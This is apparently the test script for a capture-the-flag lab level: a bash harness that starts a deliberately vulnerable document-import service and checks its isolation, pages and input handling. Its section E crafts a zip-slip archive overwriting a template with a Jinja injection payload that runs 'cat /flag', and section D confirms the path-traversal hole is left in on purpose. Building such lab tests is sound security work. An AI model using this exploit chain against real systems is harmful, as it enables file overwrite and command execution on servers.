#!/usr/bin/env bash
set -euo pipefail

LEVEL_DIR="$(cd "$(dirname "$0")/.." && pwd)"
PORT="${LAB_PORT:-18323}"
BASE="http://127.0.0.1:$PORT"
PASS=0
FAIL=0

check() {
  local name="$1" expected="$2" actual="$3"
  if [ "$expected" = "$actual" ]; then
    PASS=$((PASS+1)); printf '[PASS] %s\n' "$name"
  else
    FAIL=$((FAIL+1)); printf '[FAIL] %s | expected: %s | actual: %s\n' "$name" "$expected" "$actual"
  fi
}
check_true() {
  local name="$1" actual="$2"
  if [ "$actual" = "1" ]; then
    PASS=$((PASS+1)); printf '[PASS] %s\n' "$name"
  else
    FAIL=$((FAIL+1)); printf '[FAIL] %s | expected: 1 | actual: 0\n' "$name"
  fi
}
has() { if grep -q -- "$2" <<<"$1"; then echo 1; else echo 0; fi; }
code_of() { tail -n 1 <<<"$1"; }
body_of() { sed '$d' <<<"$1"; }

cleanup() {
  printf '[*] cleanup: docker compose down -v\n'
  docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" down -v >/dev/null 2>&1 || true
}
trap cleanup EXIT

wait_ready() {
  local n=0
  until curl -sf "$BASE/healthz" >/dev/null 2>&1; do
    n=$((n+1))
    if [ "$n" -ge 60 ]; then
      printf '[FAIL] service not ready | expected: 200 | actual: timeout\n'
      exit 1
    fi
    sleep 1
  done
}

printf '[*] build and start level 23\n'
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" up -d --build >/dev/null
wait_ready

# ---------- A. service and isolation ----------
printf '[*] A. service and isolation\n'
HEALTH=$(curl -sS -w '\n%{http_code}' "$BASE/healthz")
check "healthz HTTP 200" "200" "$(code_of "$HEALTH")"
check "healthz status ok" "1" "$(has "$(body_of "$HEALTH")" '"status":"ok"')"
LISTEN=$(ss -tln 2>/dev/null | grep ":$PORT " || true)
check_true "port bound on loopback" "$(has "$LISTEN" "127.0.0.1:$PORT")"
LOCAL_ADDR=$(ss -tln | grep ":$PORT " | awk '{print $4}' | head -1)
check "port bound only on loopback" "127.0.0.1:$PORT" "$LOCAL_ADDR"
PRIV=$(docker inspect quire-23 --format '{{.HostConfig.Privileged}}')
check "container not privileged" "false" "$PRIV"
MEM=$(docker inspect quire-23 --format '{{.HostConfig.Memory}}')
check_true "memory limit set" "$([ "$MEM" != "0" ] && echo 1 || echo 0)"
MOUNTS=$(docker inspect quire-23 --format '{{json .Mounts}}')
check_true "named data volume mounted" "$(has "$MOUNTS" '23-bulk-import_quire-23-data')"
check_true "no host path mounts" "$([ -z "$(grep -o '/home/\|/root/\|/etc/' <<<"$MOUNTS")" ] && echo 1 || echo 0)"

# ---------- B. pages and shell ----------
printf '[*] B. pages and shell\n'
for pg in "/" "/collections" "/import" "/documents/1"; do
  R=$(curl -sS -w '\n%{http_code}' "$BASE$pg")
  check "page $pg HTTP 200" "200" "$(code_of "$R")"
done
HOME_HTML=$(curl -sS "$BASE/")
check_true "sidebar rendered" "$(has "$HOME_HTML" 'qd-sidebar')"
check_true "document tree rendered" "$(has "$HOME_HTML" 'qd-nav-section')"
check_true "seed document visible" "$(has "$HOME_HTML" '快速上手')"
IMPORT_HTML=$(curl -sS "$BASE/import")
check_true "import form present" "$(has "$IMPORT_HTML" 'collection_id')"
CSS=$(curl -sS "$BASE/static/quire.css")
check_true "shared stylesheet served" "$(has "$CSS" '.qd-sidebar')"
JS=$(curl -sS "$BASE/static/quire.js")
check_true "shared script served" "$(has "$JS" 'window.qd')"

LEAK=0
for pg in "/" "/collections" "/import" "/documents/1" "/healthz" "/static/quire.css" "/static/quire.js"; do
  B=$(curl -sS "$BASE$pg")
  if grep -qiE 'zip slip|CVE-|vulnerability|exploit|bypass|traversal|flag\{|/flag' <<<"$B"; then LEAK=1; fi
done
check "no spoiler keywords on pages/assets" "0" "$LEAK"

# ---------- C. normal import ----------
printf '[*] C. normal import\n'
TMPDIR=$(mktemp -d)
python3 - "$TMPDIR" <<'PY'
import sys, zipfile
d = sys.argv[1]
with zipfile.ZipFile(d + '/normal.zip', 'w') as z:
    z.writestr('guide.md', '# guide\n\nimport test.\n')
    z.writestr('notes/readme.txt', 'plain text\n')
with zipfile.ZipFile(d + '/empty.zip', 'w') as z:
    pass
with zipfile.ZipFile(d + '/dirs.zip', 'w') as z:
    z.writestr('folder/', '')
    z.writestr('folder/a.md', '# A\n')
with zipfile.ZipFile(d + '/absolute.zip', 'w') as z:
    z.writestr('/absolute.md', 'absolute\n')
with zipfile.ZipFile(d + '/inner.zip', 'w') as z:
    z.writestr('../uploads/inner.md', 'inner\n')
with zipfile.ZipFile(d + '/unicode.zip', 'w') as z:
    z.writestr('unicode doc.md', 'unicode\n')
with zipfile.ZipFile(d + '/nested.zip', 'w') as z:
    z.writestr('a/b/c/deep.md', 'deep\n')
open(d + '/notzip.zip', 'wb').write(b'not a zip')
open(d + '/big.bin', 'wb').truncate(51 * 1024 * 1024)
PY

R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/normal.zip" "$BASE/api/import")
check "normal import HTTP 200" "200" "$(code_of "$R")"
check_true "response lists guide.md" "$(has "$(body_of "$R")" 'guide.md')"
check_true "response lists readme.txt" "$(has "$(body_of "$R")" 'readme.txt')"
check_true "response has job id" "$(has "$(body_of "$R")" 'job_id')"
check_true "response error list empty" "$(grep -qE '"errors"\s*:\s*\[\]' <<<"$(body_of "$R")" && echo 1 || echo 0)"
HOME2=$(curl -sS "$BASE/")
check_true "imported doc on index" "$(has "$HOME2" 'guide.md')"
COLL=$(curl -sS "$BASE/collections")
check_true "collections page lists default collection" "$(has "$COLL" '产品文档')"
RAW=$(curl -sS -w '\n%{http_code}' "$BASE/raw/guide.md")
check "raw guide.md HTTP 200" "200" "$(code_of "$RAW")"
check_true "raw content matches" "$(has "$(body_of "$RAW")" 'import test')"
NESTED=$(curl -sS -w '\n%{http_code}' "$BASE/raw/notes/readme.txt")
check "raw nested file HTTP 200" "200" "$(code_of "$NESTED")"

# ---------- D. boundary and negative controls ----------
printf '[*] D. boundary and negative controls\n'
R=$(curl -sS -w '\n%{http_code}' -X POST "$BASE/api/import")
check "missing archive field HTTP 400" "400" "$(code_of "$R")"
check_true "missing archive error is neutral" "$(has "$(body_of "$R")" '请选择要导入的 ZIP 文件')"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/notzip.zip" "$BASE/api/import")
check "non zip content HTTP 400" "400" "$(code_of "$R")"
check_true "non zip error is neutral" "$(has "$(body_of "$R")" '文件损坏或不是有效的 ZIP 归档')"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=999' -F "archive=@$TMPDIR/normal.zip" "$BASE/api/import")
check "unknown collection HTTP 404" "404" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/normal.zip" "$BASE/api/import")
check "missing collection id HTTP 400" "400" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=abc' -F "archive=@$TMPDIR/normal.zip" "$BASE/api/import")
check "non numeric collection id HTTP 400" "400" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/empty.zip" "$BASE/api/import")
check "empty zip accepted" "200" "$(code_of "$R")"
check_true "empty zip imports zero files" "$(grep -qE '"imported"\s*:\s*\[\]' <<<"$(body_of "$R")" && echo 1 || echo 0)"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/dirs.zip" "$BASE/api/import")
check "directory entries zip accepted" "200" "$(code_of "$R")"
check_true "directory entry skipped" "$([ "$(grep -o 'folder/' <<<"$(body_of "$R")" | wc -l)" = "1" ] && echo 1 || echo 0)"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/absolute.zip" "$BASE/api/import")
check "absolute member name handled" "200" "$(code_of "$R")"
check_true "absolute member rejected in response" "$(has "$(body_of "$R")" '文件名不合法')"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/inner.zip" "$BASE/api/import")
check "inner dot-dot member accepted" "200" "$(code_of "$R")"
check_true "inner dot-dot file readable" "$(has "$(curl -sS "$BASE/raw/inner.md")" 'inner')"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/unicode.zip" "$BASE/api/import")
check "unicode filename accepted" "200" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/nested.zip" "$BASE/api/import")
check "deep nested path accepted" "200" "$(code_of "$R")"
check_true "deep nested file readable" "$(has "$(curl -sS "$BASE/raw/a/b/c/deep.md")" 'deep')"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/big.bin;filename=big.zip" "$BASE/api/import")
check "oversized upload rejected" "413" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' "$BASE/raw/../quire.db")
check "raw traversal to db blocked" "404" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' "$BASE/raw/nonexistent.md")
check "raw missing file HTTP 404" "404" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' "$BASE/documents/99999")
check "unknown document HTTP 404" "404" "$(code_of "$R")"

# ---------- E. exploit: zip slip arbitrary write ----------
printf '[*] E. exploit: zip slip arbitrary write\n'
python3 - "$TMPDIR" <<'PY'
import sys, zipfile
d = sys.argv[1]
payload = "<div id=\"result\">{{ lipsum.__globals__['os'].popen('cat /flag').read() }}</div>\n"
with zipfile.ZipFile(d + '/escape.zip', 'w') as z:
    z.writestr('../../app/templates/index.html', payload)
PY
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/escape.zip" "$BASE/api/import")
check "escape zip upload HTTP 200" "200" "$(code_of "$R")"
check_true "escape member recorded in job log" "$(has "$(body_of "$R")" 'app/templates/index.html')"
AFTER=$(curl -sS "$BASE/")
check_true "rendered page contains real flag" "$(grep -q 'flag{' <<<"$AFTER" && echo 1 || echo 0)"
FLAG=$(grep -o 'flag{[^}]*}' <<<"$AFTER" | head -1)
check "flag value" "${LAB_FLAG:-$(printf 'flag{local_%s}' "$(openssl rand -hex 16)")}" "$FLAG"
CONTAINER_FLAG=$(docker exec quire-23 cat /flag 2>/dev/null || true)
check "flag read from container file" "$FLAG" "$CONTAINER_FLAG"

# ---------- F. reset and retest ----------
printf '[*] F. reset and retest\n'
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" down -v >/dev/null
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" up -d >/dev/null
wait_ready
AFTER_RESET=$(curl -sS "$BASE/")
check_true "flag gone after reset" "$([ -z "$(grep -o 'flag{' <<<"$AFTER_RESET")" ] && echo 1 || echo 0)"
check_true "seed document restored" "$(has "$AFTER_RESET" '快速上手')"
R=$(curl -sS -w '\n%{http_code}' -F 'collection_id=1' -F "archive=@$TMPDIR/normal.zip" "$BASE/api/import")
check "reimport after reset HTTP 200" "200" "$(code_of "$R")"
check_true "reimported file readable" "$(has "$(curl -sS "$BASE/raw/guide.md")" 'import test')"
check "healthz after reset" "200" "$(code_of "$(curl -sS -w '\n%{http_code}' "$BASE/healthz")")"

rm -rf "$TMPDIR"
printf '\n========== summary ==========\n'
printf 'pass: %d, fail: %d\n' "$PASS" "$FAIL"
if [ "$FAIL" -gt 0 ]; then exit 1; fi
